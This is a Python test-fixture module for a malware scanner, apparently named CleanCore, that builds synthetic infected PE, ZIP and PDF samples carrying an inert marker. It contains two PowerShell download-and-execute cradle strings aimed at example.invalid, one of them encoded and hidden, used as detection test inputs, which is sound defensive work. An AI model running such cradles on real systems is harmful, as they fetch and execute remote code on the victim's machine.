"""End-to-end scenario builders. Everything here is HARMLESS synthetic data.

Nothing built here is ever executed. "Infected" files only carry CleanCore's inert SYNTHETIC_MARKER,
which the built-in YARA rule reports as a HIGH detection. The signed-program scenarios reuse the
official, Authenticode-signed python.exe of the running interpreter as a stand-in "vendor program".
"""

from __future__ import annotations

import hashlib
import struct
import sys
from functools import lru_cache
from pathlib import Path

from tests.fixtures.builders import DATA, SYNTHETIC_MARKER, TEXT, make_pdf, make_pe, make_zip

HARMLESS_TEXT = b"Quarterly notes.\r\nNothing to see here, just ordinary text.\r\n"
PS1_CRADLE = (
    "# synthetic test script - never run\r\n"
    "$u = 'http://example.invalid/stage2.ps1'\r\n"
    "IEX (New-Object Net.WebClient).DownloadString($u)\r\n"
)
# A stronger (HIGH severity) variant: encoded command + hidden window + download primitive. Inert text.
PS1_ENCODED_CRADLE = (
    "# synthetic test script - never run\r\n"
    "powershell -w hidden -ep bypass -enc " + "QQBCAEMA" * 10 + "\r\n"
    "# (New-Object Net.WebClient).DownloadString('http://example.invalid/x')\r\n"
)


def sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def file_sha256(path: str | Path) -> str:
    return sha256(Path(path).read_bytes())


def write(path: Path, data: bytes) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)
    return path


# --------------------------------------------------------------------------- signed host (python.exe)
def signed_python_path() -> Path:
    return Path(getattr(sys, "_base_executable", None) or sys.executable)


@lru_cache(maxsize=1)
def signed_python_bytes() -> bytes | None:
    """Bytes of the official python.exe if (and only if) it is validly Authenticode-signed here."""
    if sys.platform != "win32":
        return None
    p = signed_python_path()
    if not p.is_file():
        return None
    try:
        from cleancore.inspection.signatures import verify_file
    except Exception:  # noqa: BLE001 - any failure means 'cannot use the signed host'
        return None
    try:
        if verify_file(p).status != "valid":
            return None
    except Exception:  # noqa: BLE001 - any failure means 'cannot use the signed host'
        return None
    return p.read_bytes()


def pe_section_raw(data: bytes, name: str) -> tuple[int, int]:
    """(raw_offset, raw_size) of a section, parsed by hand (no third-party dependency)."""
    e_lfanew = struct.unpack_from("<I", data, 0x3C)[0]
    nsect = struct.unpack_from("<H", data, e_lfanew + 6)[0]
    opt_size = struct.unpack_from("<H", data, e_lfanew + 20)[0]
    sh = e_lfanew + 24 + opt_size
    for i in range(nsect):
        off = sh + 40 * i
        sname = data[off:off + 8].rstrip(b"\x00").decode("ascii", "replace")
        raw_size, raw_off = struct.unpack_from("<II", data, off + 16)
        if sname == name:
            return raw_off, raw_size
    raise KeyError(name)


# --------------------------------------------------------------------------- scenario payloads
def clean_pe() -> bytes:
    return make_pe()


def zip_with_marker() -> tuple[bytes, bytes]:
    """(zip bytes, harmless member bytes). Members: notes.txt (harmless) and payload.bin (marker)."""
    payload = b"MZ-not-really\x00" + SYNTHETIC_MARKER + b"\x00" * 32
    return make_zip({"notes.txt": HARMLESS_TEXT, "payload.bin": payload}), HARMLESS_TEXT


def pdf_with_js() -> bytes:
    return make_pdf(javascript="app.alert('CleanCore synthetic test');")


def signed_with_appended(python: bytes) -> bytes:
    return python + b"\x00" * 8 + SYNTHETIC_MARKER + b"\x00" * 64


def prepender(python: bytes) -> bytes:
    """Synthetic 'prepender infector': a tiny marked PE whose overlay carries the intact host program."""
    return make_pe(
        sections=[(".text", b"\xc3" + b"\x90" * 15 + SYNTHETIC_MARKER, TEXT), (".data", b"prep\x00", DATA)],
        overlay=python,
    )


def code_infected_pe() -> bytes:
    return make_pe(sections=[(".text", b"\xc3" + b"\x90" * 15 + SYNTHETIC_MARKER, TEXT),
                             (".data", b"hello world\x00", DATA)])


def code_infected_python(python: bytes) -> bytes:
    """python.exe whose .text bytes were overwritten with the marker (breaks the signature)."""
    off, size = pe_section_raw(python, ".text")
    assert size > 0x400
    buf = bytearray(python)
    pos = off + 0x200
    buf[pos:pos + len(SYNTHETIC_MARKER)] = SYNTHETIC_MARKER
    return bytes(buf)


def unsigned_overlay_marker() -> tuple[bytes, bytes]:
    """(infected, expected stripped image) - unsigned PE with the marker only in its overlay."""
    image = make_pe()
    return image + b"\x00" * 16 + SYNTHETIC_MARKER + b"\x00" * 16, image
